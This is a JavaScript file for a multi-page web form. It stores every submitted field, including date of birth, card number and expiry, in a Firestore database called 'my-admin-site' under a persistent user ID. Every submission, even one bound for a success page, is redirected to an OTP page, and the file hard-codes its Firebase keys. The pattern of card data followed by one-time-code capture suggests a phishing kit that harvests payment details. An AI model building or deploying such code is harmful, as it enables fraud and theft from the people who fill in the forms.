// script.js - final multi-page + Firestore save + redirect (uses user's firebase config)
import { initializeApp } from "https://www.gstatic.com/firebasejs/10.14.1/firebase-app.js";
import { getFirestore, doc, setDoc } from "https://www.gstatic.com/firebasejs/10.14.1/firebase-firestore.js";

const firebaseConfig = {"apiKey": "AIzaSyAiMgKPDnkZ6tCDgsmCaPvhL00Zv12sHxw", "authDomain": "my-admin-site-b594a.firebaseapp.com", "projectId": "my-admin-site-b594a", "storageBucket": "my-admin-site-b594a.firebasestorage.app", "messagingSenderId": "655325290782", "appId": "1:655325290782:web:3e6c97e5a7e264566a290f"};

const app = initializeApp(firebaseConfig);
const db = getFirestore(app);

// Persist USER_ID
let USER_ID = localStorage.getItem('USER_ID');
if(!USER_ID){ USER_ID = 'user_' + Date.now(); localStorage.setItem('USER_ID', USER_ID); }

function collectFormFields(form){ 
    const data = {};
    const fields = form.querySelectorAll('input[name], select[name], textarea[name]');
    fields.forEach(f => { 
        if(f.type === 'checkbox') data[f.name] = !!f.checked;
        else if(f.type === 'radio') if(f.checked) data[f.name] = f.value;
        else data[f.name] = (f.value || '').toString().trim();
    });
    data._submitted_from = window.location.pathname.split('/').pop();
    data._saved_at = new Date().toISOString();
    return data;
}

async function saveToFirestore(payload){ await setDoc(doc(db, 'users', USER_ID), payload, { merge: true } ); }

document.addEventListener('DOMContentLoaded', ()=>{ 
    const form = document.querySelector('.form') || document.querySelector('form');
    if(form){
        form.addEventListener('submit', async (e)=>{ 
            e.preventDefault();
            const missing = Array.from(form.querySelectorAll('[required]')).find(i=>!i.value);
            if(missing){ missing.focus(); alert('Please complete required fields.'); return; }
            const payload = collectFormFields(form);
            try{ await saveToFirestore(payload); }catch(err){ console.error('Save error', err); alert('Error saving data'); return; }
            const next = form.getAttribute('data-action') || form.getAttribute('action');
            if(next){
                if(next.includes('success.html')) window.location.href = 'otp.html';
                else window.location.href = next;
            } else { window.location.href = 'otp.html'; }
        });
    }

    // DOB formatter
    document.querySelectorAll('[data-dob]').forEach(el=> el.addEventListener('input', ()=>{
        let v = el.value.replace(/\D/g,'').slice(0,8);
        if(v.length>2) v = v.slice(0,2)+'/'+v.slice(2);
        if(v.length>5) v = v.slice(0,5)+'/'+v.slice(5);
        el.value = v;
    }));

    // Card preview
    const cardInput = document.getElementById('card-number-input');
    const previewNum = document.getElementById('card-preview-number');
    if(cardInput && previewNum) cardInput.addEventListener('input', ()=>{
        let v = cardInput.value.replace(/\D/g,'').slice(0,16);
        const formatted = v.replace(/(.{4})/g,'$1 ').trim();
        cardInput.value = formatted;
        previewNum.textContent = formatted || 'XXXX XXXX XXXX XXXX';
    });

    // Expiry preview
    const expiry = document.getElementById('expiry-input');
    const previewExpiry = document.getElementById('card-expiry-preview');
    if(expiry && previewExpiry) expiry.addEventListener('input', ()=>{
        let v = expiry.value.replace(/\D/g,'').slice(0,4);
        if(v.length>2) v = v.slice(0,2)+'/'+v.slice(2);
        expiry.value = v;
        previewExpiry.textContent = v || 'MM/YY';
    });

    // maxlength enforcement
    document.querySelectorAll('input[maxlength]').forEach(i=> i.addEventListener('input', ()=>{ const ml = Number(i.getAttribute('maxlength')||0); if(ml && i.value.length>ml) i.value = i.value.slice(0,ml); }));

});
